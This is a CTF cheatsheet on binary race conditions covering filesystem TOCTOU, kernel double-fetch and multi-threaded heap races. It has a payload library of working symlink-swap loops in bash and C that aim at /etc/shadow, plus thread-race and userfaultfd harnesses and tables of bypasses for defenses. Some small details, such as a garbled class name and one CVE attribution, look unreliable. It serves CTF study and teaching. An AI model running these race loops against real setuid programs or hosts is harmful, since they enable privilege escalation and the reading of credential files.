# Binary Race Conditions / TOCTOU — CTF Pwn Cheatsheet

> Multi-threaded / multi-process race bugs in compiled binaries. Same idea as web race conditions but at the syscall / library / heap level. CTF reality: 90% of binary race CTFs are **TOCTOU on filesystem** (check then use), **double-fetch in kernel**, or **heap race across threads** (malloc/free without lock).
> **Beginner path**: §0–§2 mental model. §3 (TOCTOU file races) is the most common CTF pattern. §4–§5 for thread races.

---

## 0. Mental model

Three families:

1. **TOCTOU (Time-of-Check / Time-of-Use)** — kernel/binary checks state, then uses it. Between the two, attacker changes state.
2. **Double-fetch** — kernel reads usermem twice, gets different values (LSAT/NSPRACE class).
3. **Thread races** — heap or shared state without locks.

### Signals

- Setuid/privileged binary that opens/stats a file the user can control.
- `access(file, R_OK)` followed by `open(file)`.
- `stat(file)` followed by `open(file)` based on result.
- Multi-threaded service with shared malloc.
- Two-step "create then use" patterns.
- Kernel ioctl that reads user struct twice.

---

## 1. TOCTOU primer

The simplest version:

```c
// setuid root binary
if (access(user_path, R_OK) == 0) {
    fd = open(user_path, O_RDONLY);   // reopen
    // ... read fd ...
}
```

`access` checks if the REAL UID has access. `open` uses the EFFECTIVE UID (root). Between the two: attacker swaps `user_path` from "/tmp/myfile" (which they can read) to "/etc/shadow" (root-only).

Win:

```bash
while true; do
    rm /tmp/x
    ln -s /tmp/safe /tmp/x         # symlink to safe file
done &

# In another shell:
while true; do
    rm /tmp/x
    ln -s /etc/shadow /tmp/x       # swap
done &

# Run vulnerable binary:
./victim /tmp/x
```

Race: when `access` runs, link points to /tmp/safe (passes). When `open` runs, link points to /etc/shadow → reads shadow.

### 1.1 Speeding up TOCTOU

```c
// C version, faster
while (1) {
    unlink("/tmp/x"); symlink("/tmp/safe", "/tmp/x");
    unlink("/tmp/x"); symlink("/etc/shadow", "/tmp/x");
}
```

Or with inotify to time exactly when `access` returns.

### 1.2 Defenses → bypasses

| Defense | Bypass |
|---|---|
| `O_NOFOLLOW` — refuse symlinks | Replace file itself (not symlink), use bind mount, use dir-replacement |
| Verify-by-fd | Re-open via /proc/self/fd → still a different path |
| `realpath()` then check | Race after realpath returns |
| Drop privs before open | If properly done, no race; usually done improperly |

---

## 2. Tools for TOCTOU exploitation

### 2.1 `crashfork`-style brute

In a loop, swap filesystem state. Run victim many times.

```bash
# Terminal 1: race
while :; do
    ln -sfn /etc/shadow /tmp/race
    ln -sfn /tmp/safe /tmp/race
done

# Terminal 2: victim
while :; do ./victim /tmp/race; done
```

### 2.2 `inotifywait` to time precisely

```bash
inotifywait -e access /tmp/race &
# When access() fires, swap immediately
```

### 2.3 `unshare` to control filesystem namespace

Create unprivileged user namespace with controllable mount table.

### 2.4 Specific kernel bug exploits

`Dirty Pipe` (CVE-2022-0847), `Dirty COW` (CVE-2016-5195) — race-condition kernel bugs with public exploits.

---

## 3. TOCTOU file race patterns

### 3.1 access() + open()

```c
if (access("/tmp/file", R_OK) == 0)
    fd = open("/tmp/file", O_RDONLY);
```

→ Symlink swap (§1).

### 3.2 stat() + open()

```c
if (stat(path, &st) == 0 && S_ISREG(st.st_mode))
    fd = open(path, ...);
```

→ Swap regular file for symlink to target.

### 3.3 mkdir + chdir + chroot

```c
mkdir("foo", 0755);
chroot("foo");
```

→ Swap "foo" between mkdir and chroot — but chroot needs CAP_SYS_CHROOT, so usually requires already being root.

### 3.4 fopen + chmod

```c
fp = fopen(path, "w");
chmod(path, 0644);
```

→ Race: swap path between fopen and chmod → chmod targets a different file (privilege escalation if it makes /etc/shadow world-readable).

### 3.5 stat-based authorization

```c
stat(path, &st);
if (st.st_uid == getuid()) {  // user owns the file
    open(path, ...);          // open it
}
```

→ Race the file's ownership between stat and open.

---

## 4. Heap race conditions

When two threads call `malloc`/`free` concurrently without proper locking, the heap state can become inconsistent.

### 4.1 Glibc tcache + threads

Tcache is **per-thread**. Each thread has its own tcache. Cross-thread races only matter for the main arena (the global arena) or for shared chunks.

But: if thread A frees a chunk and thread B mallocs the same size, B may pull from main arena's unsorted bin. Concurrent access there can corrupt links.

### 4.2 Userspace thread races

```c
pthread_create(&t, NULL, worker, &shared_state);
pthread_create(&t2, NULL, worker, &shared_state);

void *worker(void *arg) {
    state *s = arg;
    if (s->ptr != NULL) {     // check
        // ... thread switch happens here ...
        free(s->ptr);          // use
    }
}
```

Thread A enters condition, thread B frees first. Now A frees same pointer → double free.

### 4.3 Exploiting heap race

Use pthreads in your exploit:

```c
pthread_t t1, t2;
pthread_create(&t1, NULL, alloc_then_free, NULL);
pthread_create(&t2, NULL, alloc_then_free, NULL);
```

In pwntools (Python doesn't have great pthreads, but use `threading`):

```python
import threading
def hit(): io.sendline(b'alloc'); io.sendline(b'free')
t1 = threading.Thread(target=hit)
t2 = threading.Thread(target=hit)
t1.start(); t2.start()
t1.join(); t2.join()
```

Better: use single-packet attack equivalent via raw socket → bunched syscalls.

---

## 5. Kernel double-fetch

Kernel reads from user memory twice. Between reads, attacker modifies. Kernel processes inconsistent state.

```c
// kernel side
struct ioctl_arg arg;
copy_from_user(&arg, user_ptr, sizeof(arg));
size = arg.size;                    // first fetch
if (size > MAX) return -EINVAL;
copy_from_user(buf, user_ptr2, size);  // size is rechecked? NO — uses cached.
// But sometimes:
if (((struct ioctl_arg*)user_ptr)->size > MAX) ...     // re-reads from user!
```

If kernel checks user-memory directly twice → race.

### 5.1 Exploitation pattern

Thread A: trigger the ioctl.
Thread B: continuously flip `user_ptr->size` between safe and dangerous values.

```c
// Thread B
volatile uint32_t *size_field = (uint32_t*)user_ptr;
while (1) {
    *size_field = 100;
    *size_field = 0xFFFFFFFF;
}
```

When kernel re-reads, it sees the LARGE size → BoF.

### 5.2 Tools

`syzkaller` finds these. CTF: read source for double `copy_from_user` or `*user_ptr` patterns.

---

## 6. Specific binary race CTF archetypes

| Pattern | Setup | Win |
|---|---|---|
| **Setuid + access/open** | classical | symlink swap |
| **Web service handling files** | concurrent uploads | TOCTOU on temp file |
| **Multi-threaded server malloc/free** | shared state | heap corruption |
| **Kernel ioctl double-fetch** | unsafe re-read | kernel BoF |
| **`/proc/self/mem` write race** | Dirty COW class | privesc |
| **Pipe race (Dirty Pipe)** | CVE-2022-0847 | overwrite any file |
| **`mremap` race** | older bug | mem corruption |
| **`userfaultfd` for racing** | hold-on-page-fault primitive | precise race timing |
| **systemd-style PID-file race** | swap file between checks | privesc |
| **`/tmp/<predictable>` create race** | race file creation | overwrite as root |

---

## 7. Defenses → bypasses

| Defense | Bypass |
|---|---|
| `O_NOFOLLOW` | Use bind mount or rename trick |
| Lock around shared state | Hard stop, look for other state |
| Fixed-size double-check (size = saved_size) | Stuck, look for other variables |
| `realpath()` resolution | Race after realpath |
| Drop privs early | If properly done, hard; usually buggy |
| Mutex on heap operations | True multi-threaded race blocked |

---

## 8. Payload library

### 8.1 Symlink swap loop (bash)

```bash
while :; do ln -sfn /etc/shadow /tmp/race; ln -sfn /tmp/safe /tmp/race; done
```

### 8.2 Symlink swap (C, faster)

```c
#include <stdlib.h>
#include <unistd.h>
int main() {
    while (1) {
        unlink("/tmp/race"); symlink("/etc/shadow", "/tmp/race");
        unlink("/tmp/race"); symlink("/tmp/safe", "/tmp/race");
    }
}
```

### 8.3 Multi-thread heap race

```c
#include <pthread.h>
void *worker(void *arg) {
    while (1) {
        send_alloc();
        send_free();
    }
}
int main() {
    pthread_t t[4];
    for (int i = 0; i < 4; i++) pthread_create(&t[i], NULL, worker, NULL);
    pthread_join(t[0], NULL);
}
```

### 8.4 userfaultfd race window controller

Userfaultfd lets you control when a memory page is "ready". Pause kernel inside copy_from_user → precise race window.

```c
#include <linux/userfaultfd.h>
int uffd = syscall(SYS_userfaultfd, 0);
// ... register memory region ...
// kernel reads → blocks until you fill the page → arbitrary delay
```

(Used in real-world race bugs like CVE-2016-0728.)

---

## 9. Common gotchas

- **TOCTOU loops should be FAST** — kernel does check + use in microseconds. Use C, not bash, for the racer.
- **Use multi-core** — symlink-swap thread on one core, exploit thread on another.
- **userfaultfd is the precise tool** for kernel races — but it's been hardened on modern kernels.
- **For heap races**: tcache is per-thread, so single-thread doubling doesn't race. Cross-thread races affect main arena.
- **`/tmp` file races**: use `mkstemp` or `O_EXCL` to defend — bypass if those checks missed.
- **Race against TOCTOU** can sometimes be guaranteed with **`renameat2(RENAME_EXCHANGE)`** atomic swap.

---

## 10. Sources

- **HackTricks /linux-hardening/privilege-escalation#toctou**.
- **CTFtime "race condition" tagged writeups**.
- **Dirty Pipe / Dirty COW / userfaultfd CVE writeups**.
- **Project Zero blog** — Race condition deep dives.
- **kernel.org documentation** on file locks and atomicity.
- **`man 2 access`** — explicitly warns about TOCTOU.

---

**Print this. Binary race CTF = "swap file between two syscalls" or "two threads mess up shared heap". Symlink-swap loop in C + multi-thread server = 80% of CTF wins.**
